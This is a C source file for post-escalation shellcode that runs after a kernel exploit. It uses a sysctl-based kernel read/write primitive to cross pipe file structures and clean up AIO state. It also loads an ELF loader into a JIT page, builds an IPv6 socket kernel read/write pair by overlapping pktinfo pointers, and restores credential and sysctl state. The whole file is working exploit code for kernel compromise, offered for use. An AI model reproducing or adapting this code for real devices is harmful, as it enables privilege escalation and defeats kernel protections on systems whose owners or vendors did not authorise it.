/*
 * post_esc_nkexp.c — Post-escalation shellcode: direct elfldr load, no kexp.
 *
 * Runs after relapse grants sysctl-based kernel R/W. Creates crossed pipes,
 * cleans up AIO state, parses elfldr.elf into a pre-created JIT page, sets
 * up IPv6 socket R/W for elfldr, and calls elfldr's entry directly.
 *
 * Build (must use -O1, NOT -O2 — GCC -O2 miscompiles setsockopt buffer ptrs):
 *   gcc -nostdlib -fPIC -fno-stack-protector -fcf-protection=none -O1 \
 *       -c post_esc_nkexp.c -o post_esc_nkexp.o
 *   ld -T flat.ld -r post_esc_nkexp.o -o post_esc_nkexp_flat.o
 *   objcopy -O binary -j .text post_esc_nkexp_flat.o post_esc_nkexp.bin
 *
 * Args layout (byte offsets from args pointer):
 *   +0x00: fn_sysctl           +0x08: fn_pipe2
 *   +0x10: fn_close            +0x18: fn_aio_cancel
 *   +0x20: mw[4]               +0x30: mr[4]              +0x40: mo[4]
 *   +0x50: wl, rl, ol          +0x60: fdp
 *   +0x68: fproc               +0x70: aio_off, w_off
 *   +0x78: okind               +0x80: oid save data (72B)
 *   +0xC8: nids, nfds          +0xD0: fn_memcpy
 *   +0xD8: elfldr_staging      +0xE0: elfldr_size (u32)
 *   +0xE8: fn_jitshm_create    +0xF0: fn_mmap
 *   +0xF8: kernel_data_base    +0x100: fn_dlsym
 *   +0x108: ucred_addr         +0x110: orig_ucred[13] (52B + 4B pad → 0x148)
 *   +0x148: fn_lk_socket       +0x150: fn_lk_setsockopt
 *   +0x158: fn_pthread_create  +0x160: fn_pthread_join
 *   +0x168: data[] — cleanup_ids[nids], cleanup_fds[nfds], then output
 *
 * Output (at end of data[]):
 *   +0x00: master_pipe[0..1]   +0x08: victim_pipe[0..1]
 *   +0x10: m_fdata (u64)       +0x18: v_fdata (u64)
 *   +0x20: zeroed (i32)        +0x24: aio_cancel_rv (i32)
 *   +0x28: fds_closed (i32)    +0x2C: elfldr_rv (i32)
 *   +0x30: status (i32)        +0x34: payloadout (i32)
 */
#include <stdint.h>
#include <stddef.h>

typedef int (*sysctl_fn_t)(const int *, unsigned int, void *, size_t *,
                            const void *, size_t);
typedef int (*pipe2_fn_t)(int *, int);
typedef int (*close_fn_t)(int);
typedef int (*aio_fn_t)(uint32_t *, int, uint32_t *);
typedef void *(*memcpy_fn_t)(void *, const void *, uint64_t);
typedef int (*socket_fn_t)(int, int, int);
typedef int (*setsockopt_fn_t)(int, int, int, const void *, int);
typedef int (*jitshm_fn_t)(const char *, uint64_t, int);
typedef void *(*mmap_fn_t)(void *, uint64_t, int, int, int, uint64_t);
typedef int (*pthread_create_fn_t)(uint64_t *, void *, void *, void *);
typedef int (*pthread_join_fn_t)(uint64_t, void **);

#define FDS 0x30
#define PAGE_SIZE 0x4000

#define AF_INET6 28
#define SOCK_DGRAM 2
#define IPPROTO_IPV6 41
#define IPV6_2292PKTOPTIONS 25
#define IPV6_PKTINFO 46
#define IPV6_TCLASS 61

typedef struct {
    void *dlsym;
    int *rwpipe;
    int *rwpair;
    uintptr_t pipe_f_data;
    uintptr_t kernel_data_base;
    int *payloadout;
} elfldr_args_t;

/* ── Sysctl-based kernel R/W ── */

static void sethi(sysctl_fn_t fn, const int *mo, unsigned ol,
                  uint32_t h, uint32_t *chi) {
    if (h == *chi) return;
    uint32_t v = h;
    fn(mo, ol, 0, 0, &v, 4);
    *chi = h;
}

static uint32_t kr32(sysctl_fn_t fn, const int *mw, unsigned wl,
                     const int *mr, unsigned rl, uint32_t lo) {
    uint32_t v = lo;
    fn(mw, wl, 0, 0, &v, 4);
    uint32_t out;
    size_t len = 4;
    fn(mr, rl, &out, &len, 0, 0);
    return out;
}

static uint64_t kr64(sysctl_fn_t fn, const int *mw, unsigned wl,
                     const int *mr, unsigned rl, const int *mo, unsigned ol,
                     uint64_t addr, uint32_t *chi) {
    sethi(fn, mo, ol, (uint32_t)(addr >> 32), chi);
    uint32_t lo = kr32(fn, mw, wl, mr, rl, (uint32_t)addr);
    uint32_t hi = kr32(fn, mw, wl, mr, rl, (uint32_t)(addr + 4));
    return (uint64_t)lo | ((uint64_t)hi << 32);
}

static void kw32(sysctl_fn_t fn, const int *mw, unsigned wl,
                 const int *mr, unsigned rl, const int *mo, unsigned ol,
                 uint64_t addr, uint32_t value, uint32_t *chi) {
    sethi(fn, mo, ol, (uint32_t)(addr >> 32), chi);
    uint32_t lo = (uint32_t)addr;
    fn(mw, wl, 0, 0, &lo, 4);
    fn(mr, rl, 0, 0, &value, 4);
}

static void kw64(sysctl_fn_t fn, const int *mw, unsigned wl,
                 const int *mr, unsigned rl, const int *mo, unsigned ol,
                 uint64_t addr, uint64_t value, uint32_t *chi) {
    kw32(fn, mw, wl, mr, rl, mo, ol, addr, (uint32_t)value, chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, addr + 4, (uint32_t)(value >> 32), chi);
}

/* ── ELF loader ── */

static uintptr_t load_elfldr_elf(
    uint8_t *elf, uint32_t elf_size,
    jitshm_fn_t jitshm_create, mmap_fn_t mmap_fn,
    memcpy_fn_t mcpy, uint64_t *out_entry)
{
    typedef struct { uint8_t i[16]; uint16_t t,m; uint32_t v; uint64_t entry,phoff,shoff; uint32_t f; uint16_t es,ps,pn,ss,sn,si; } EH;
    typedef struct { uint32_t type,flags; uint64_t offset,vaddr,paddr,filesz,memsz,align; } PH;
    typedef struct { uint32_t n,type; uint64_t fl,addr,offset,size; uint32_t l,i; uint64_t al,entsz; } SH;
    typedef struct { uint64_t offset,info; int64_t addend; } RE;

    EH *eh = (EH *)elf;
    PH *ph = (PH *)(elf + eh->phoff);
    SH *sh = (SH *)(elf + eh->shoff);

    uint64_t min_va = (uint64_t)-1, max_va = 0;
    for (int i = 0; i < eh->pn; i++) {
        if (ph[i].type != 1) continue;
        if (ph[i].vaddr < min_va) min_va = ph[i].vaddr;
        uint64_t end = ph[i].vaddr + ph[i].memsz;
        if (end > max_va) max_va = end;
    }
    min_va &= ~(uint64_t)(PAGE_SIZE - 1);
    max_va = (max_va + PAGE_SIZE - 1) & ~(uint64_t)(PAGE_SIZE - 1);
    uint64_t total = max_va - min_va;

    char empty = 0;
    int jit_fd = jitshm_create(&empty, total, 7);
    if (jit_fd < 0) return 0;
    uintptr_t jit_base = (uintptr_t)mmap_fn(0, total, 7, 1, jit_fd, 0);
    if (!jit_base || jit_base == (uintptr_t)-1) return 0;

    for (int i = 0; i < eh->pn; i++) {
        if (ph[i].type != 1 || !ph[i].filesz) continue;
        mcpy((void *)(jit_base + ph[i].vaddr - min_va),
             elf + ph[i].offset, ph[i].filesz);
    }

    for (int i = 0; i < eh->sn; i++) {
        if (sh[i].type != 4) continue;
        RE *re = (RE *)(elf + sh[i].offset);
        int cnt = sh[i].size / sizeof(RE);
        for (int j = 0; j < cnt; j++) {
            if ((re[j].info & 0xFFFFFFFF) == 8)
                *(uint64_t *)(jit_base + re[j].offset - min_va) =
                    jit_base + re[j].addend - min_va;
        }
    }

    *out_entry = jit_base + eh->entry - min_va;
    return jit_base;
}

/* ── Main entry ── */

int mega3(void *args) {
    uint8_t *a = (uint8_t *)args;

    sysctl_fn_t fn  = *(sysctl_fn_t *)(a + 0x00);
    pipe2_fn_t  p2  = *(pipe2_fn_t *)(a + 0x08);
    close_fn_t  cl  = *(close_fn_t *)(a + 0x10);
    aio_fn_t    ac  = *(aio_fn_t *)(a + 0x18);
    int *mw = (int *)(a + 0x20), *mr = (int *)(a + 0x30), *mo = (int *)(a + 0x40);
    unsigned wl = *(uint32_t *)(a + 0x50);
    unsigned rl = *(uint32_t *)(a + 0x54);
    unsigned ol = *(uint32_t *)(a + 0x58);
    uint64_t fdp   = *(uint64_t *)(a + 0x60);
    uint64_t fproc = *(uint64_t *)(a + 0x68);
    uint32_t aio_off = *(uint32_t *)(a + 0x70);
    uint32_t w_off   = *(uint32_t *)(a + 0x74);
    uint32_t okind   = *(uint32_t *)(a + 0x78);
    uint32_t nids    = *(uint32_t *)(a + 0xC8);
    uint32_t nfds    = *(uint32_t *)(a + 0xCC);

    memcpy_fn_t     mcpy            = *(memcpy_fn_t *)(a + 0xD0);
    uint8_t        *elfldr_staging  = (uint8_t *)*(uint64_t *)(a + 0xD8);
    uint32_t        elfldr_size     = *(uint32_t *)(a + 0xE0);
    jitshm_fn_t     jitshm_create   = *(jitshm_fn_t *)(a + 0xE8);
    mmap_fn_t       mmap_fn         = *(mmap_fn_t *)(a + 0xF0);
    uint64_t        kernel_data_base = *(uint64_t *)(a + 0xF8);
    void           *fn_dlsym        = *(void **)(a + 0x100);
    socket_fn_t     lk_socket       = *(socket_fn_t *)(a + 0x148);
    setsockopt_fn_t lk_setsockopt   = *(setsockopt_fn_t *)(a + 0x150);
    pthread_create_fn_t pt_create   = *(pthread_create_fn_t *)(a + 0x158);
    pthread_join_fn_t   pt_join     = *(pthread_join_fn_t *)(a + 0x160);
    uint64_t        ucred_addr      = *(uint64_t *)(a + 0x108);
    uint32_t       *orig_ucred      = (uint32_t *)(a + 0x110);

    uint32_t *ids     = (uint32_t *)(a + 0x168);
    uint32_t *fds_arr = ids + nids;
    uint8_t  *out     = (uint8_t *)(fds_arr + nfds);

    uint32_t chi = 0xFFFFFFFF;
    *(int32_t *)(out + 0x30) = -1;

    /* ── Create + cross pipes ── */
    int mp[2], vp[2];
    if (p2(mp, 0) != 0) return -1;
    if (p2(vp, 0) != 0) return -2;
    *(int32_t *)(out + 0x00) = mp[0];
    *(int32_t *)(out + 0x04) = mp[1];
    *(int32_t *)(out + 0x08) = vp[0];
    *(int32_t *)(out + 0x0C) = vp[1];

    uint64_t fdt    = kr64(fn, mw, wl, mr, rl, mo, ol, fdp, &chi);
    uint64_t ofiles = fdt + 8;
    uint64_t mfp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + mp[0] * FDS, &chi);
    uint64_t mfd = kr64(fn, mw, wl, mr, rl, mo, ol, mfp, &chi);
    uint64_t vfp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + vp[0] * FDS, &chi);
    uint64_t vfd = kr64(fn, mw, wl, mr, rl, mo, ol, vfp, &chi);
    *(uint64_t *)(out + 0x10) = mfd;
    *(uint64_t *)(out + 0x18) = vfd;
    kw32(fn, mw, wl, mr, rl, mo, ol, mfd + 0x10, (uint32_t)vfd, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, mfd + 0x14, (uint32_t)(vfd >> 32), &chi);

    int pf[4] = { mp[0], mp[1], vp[0], vp[1] };
    for (int i = 0; i < 4; i++) {
        uint64_t fp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + pf[i] * FDS, &chi);
        sethi(fn, mo, ol, (uint32_t)((fp + 0x28) >> 32), &chi);
        uint32_t cnt = kr32(fn, mw, wl, mr, rl, (uint32_t)(fp + 0x28));
        kw32(fn, mw, wl, mr, rl, mo, ol, fp + 0x28, cnt + 1, &chi);
    }

    /* ── AIO waiter cleanup ── */
    uint64_t at = kr64(fn, mw, wl, mr, rl, mo, ol, fproc + aio_off, &chi);
    int zeroed = 0;
    for (uint32_t i = 0; i < nids; i++) {
        uint32_t aid = ids[i];
        uint64_t bk = kr64(fn, mw, wl, mr, rl, mo, ol,
                           at + (aid % 0x2000) / 0x80 * 8, &chi);
        if (!bk) continue;
        uint64_t en = kr64(fn, mw, wl, mr, rl, mo, ol,
                           bk + (aid % 0x80) * 0x30 + 0x10, &chi);
        if (!en) continue;
        uint64_t ba = kr64(fn, mw, wl, mr, rl, mo, ol, en + 0x10, &chi);
        if (!ba) continue;
        uint64_t w = kr64(fn, mw, wl, mr, rl, mo, ol, ba + w_off, &chi);
        if (w) {
            kw32(fn, mw, wl, mr, rl, mo, ol, ba + w_off, 0, &chi);
            kw32(fn, mw, wl, mr, rl, mo, ol, ba + w_off + 4, 0, &chi);
            zeroed++;
        }
    }
    *(int32_t *)(out + 0x20) = zeroed;
    *(int32_t *)(out + 0x24) = ac(ids, nids, ids);
    int closed = 0;
    for (uint32_t i = 0; i < nfds; i++) { cl(fds_arr[i]); closed++; }
    *(int32_t *)(out + 0x28) = closed;

    /* ── Create JIT page + load elfldr ELF ── */
    uint64_t entry_addr = 0;
    if (!load_elfldr_elf(elfldr_staging, elfldr_size,
                         jitshm_create, mmap_fn, mcpy, &entry_addr))
        { *(int32_t *)(out + 0x30) = -10; return -10; }

    /* ── IPv6 socket R/W pair for elfldr ── */
    int rwpair[2], rwpipe[2];

    rwpair[0] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if (rwpair[0] < 0) { *(int32_t *)(out + 0x30) = -20; return -20; }

    volatile uint8_t cmsg[24];
    for (int i = 0; i < 24; i++) cmsg[i] = 0;
    cmsg[0] = 20;  cmsg[4] = IPPROTO_IPV6;  cmsg[8] = IPV6_TCLASS;
    void *cmsg_p;
    __asm__ volatile("lea %1, %0" : "=r"(cmsg_p) : "m"(cmsg));
    int sr = lk_setsockopt(rwpair[0], IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsg_p, 24);
    if (sr != 0) { *(int32_t *)(out + 0x2C) = sr; *(int32_t *)(out + 0x30) = -22; return -22; }

    rwpair[1] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if (rwpair[1] < 0) { *(int32_t *)(out + 0x30) = -21; return -21; }

    volatile uint8_t pktinfo[20];
    for (int i = 0; i < 20; i++) pktinfo[i] = 0;
    void *pktinfo_p;
    __asm__ volatile("lea %1, %0" : "=r"(pktinfo_p) : "m"(pktinfo));
    sr = lk_setsockopt(rwpair[1], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_p, 20);
    if (sr != 0) { *(int32_t *)(out + 0x2C) = sr; *(int32_t *)(out + 0x30) = -23; return -23; }

    if (p2(rwpipe, 0) != 0) { *(int32_t *)(out + 0x30) = -24; return -24; }

    for (int i = 0; i < 2; i++) {
        uint64_t fp = kr64(fn, mw, wl, mr, rl, mo, ol,
                           ofiles + rwpair[i] * FDS, &chi);
        sethi(fn, mo, ol, (uint32_t)((fp + 0x28) >> 32), &chi);
        uint32_t cnt = kr32(fn, mw, wl, mr, rl, (uint32_t)(fp + 0x28));
        kw32(fn, mw, wl, mr, rl, mo, ol, fp + 0x28, cnt + 1, &chi);
    }

    /* ── Overlap pktinfo pointers ── */
    uint64_t master_opts, victim_opts;
    for (int i = 0; i < 2; i++) {
        uint64_t fp   = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + rwpair[i] * FDS, &chi);
        uint64_t so   = kr64(fn, mw, wl, mr, rl, mo, ol, fp, &chi);
        uint64_t pcb  = kr64(fn, mw, wl, mr, rl, mo, ol, so + 0x18, &chi);
        uint64_t opts = kr64(fn, mw, wl, mr, rl, mo, ol, pcb + 0x120, &chi);
        if (i == 0) master_opts = opts; else victim_opts = opts;
    }
    kw64(fn, mw, wl, mr, rl, mo, ol, master_opts + 0x10, victim_opts + 0x10, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, master_opts + 0xC0, 0x13370000, &chi);

    uint64_t rpipe_fp = kr64(fn, mw, wl, mr, rl, mo, ol, ofiles + rwpipe[0] * FDS, &chi);
    uint64_t rpipe_f_data = kr64(fn, mw, wl, mr, rl, mo, ol, rpipe_fp, &chi);

    /* ── Spawn elfldr on its own thread ──
     * elfldr re-escalates itself via elfldr_raise_privileges() using
     * IPv6 socket R/W. Meanwhile we restore ucred + OIDs on this thread
     * while elfldr is starting up, then join. */
    int payloadout = 0;
    elfldr_args_t elfldr_args = {
        .dlsym = fn_dlsym,
        .rwpipe = rwpipe,
        .rwpair = rwpair,
        .pipe_f_data = rpipe_f_data,
        .kernel_data_base = kernel_data_base,
        .payloadout = &payloadout,
    };
    uint64_t thread_handle = 0;
    int pcr = pt_create(&thread_handle, 0, (void *)entry_addr, &elfldr_args);
    if (pcr != 0) { *(int32_t *)(out + 0x2C) = pcr; *(int32_t *)(out + 0x30) = -30; return -30; }

    /* ── Restore ucred while elfldr runs on its thread ── */
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x04, orig_ucred[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x08, orig_ucred[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x0C, orig_ucred[2], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x10, orig_ucred[3], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x14, orig_ucred[4], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x18, orig_ucred[5], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x68, orig_ucred[6], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x6C, orig_ucred[7], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x60, orig_ucred[8], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x64, orig_ucred[9], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x30, orig_ucred[10], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x34, orig_ucred[11], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ucred_addr + 0x80, orig_ucred[12], &chi);

    /* ── OID restore (kills sysctl R/W) ── */
    uint64_t ck = *(uint64_t *)(a + 0x80), ca = *(uint64_t *)(a + 0x88);
    uint32_t *sc = (uint32_t *)(a + 0x90);
    uint64_t bk2 = *(uint64_t *)(a + 0x98), ba2 = *(uint64_t *)(a + 0xA0);
    uint32_t *sb = (uint32_t *)(a + 0xA8);
    uint64_t ak = *(uint64_t *)(a + 0xB0), aa = *(uint64_t *)(a + 0xB8);
    uint32_t *sa = (uint32_t *)(a + 0xC0);

    sethi(fn, mo, ol, (uint32_t)(ck >> 32), &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ca, sc[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ca + 4, sc[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck - 0x1C + 0x58, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ck - 0x1C + 0x5C, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ba2, sb[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ba2 + 4, sb[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2 - 0x1C + 0x58, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, bk2 - 0x1C + 0x5C, 0, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ak, okind, &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, aa, sa[0], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, aa + 4, sa[1], &chi);
    kw32(fn, mw, wl, mr, rl, mo, ol, ak - 0x1C + 0x5C, 0, &chi);

    /* ── Wait for elfldr thread ── */
    pt_join(thread_handle, 0);
    *(int32_t *)(out + 0x2C) = payloadout;
    *(int32_t *)(out + 0x34) = (int32_t)(thread_handle & 0xFFFFFFFF);

    *(int32_t *)(out + 0x30) = 0;
    return 0;
}
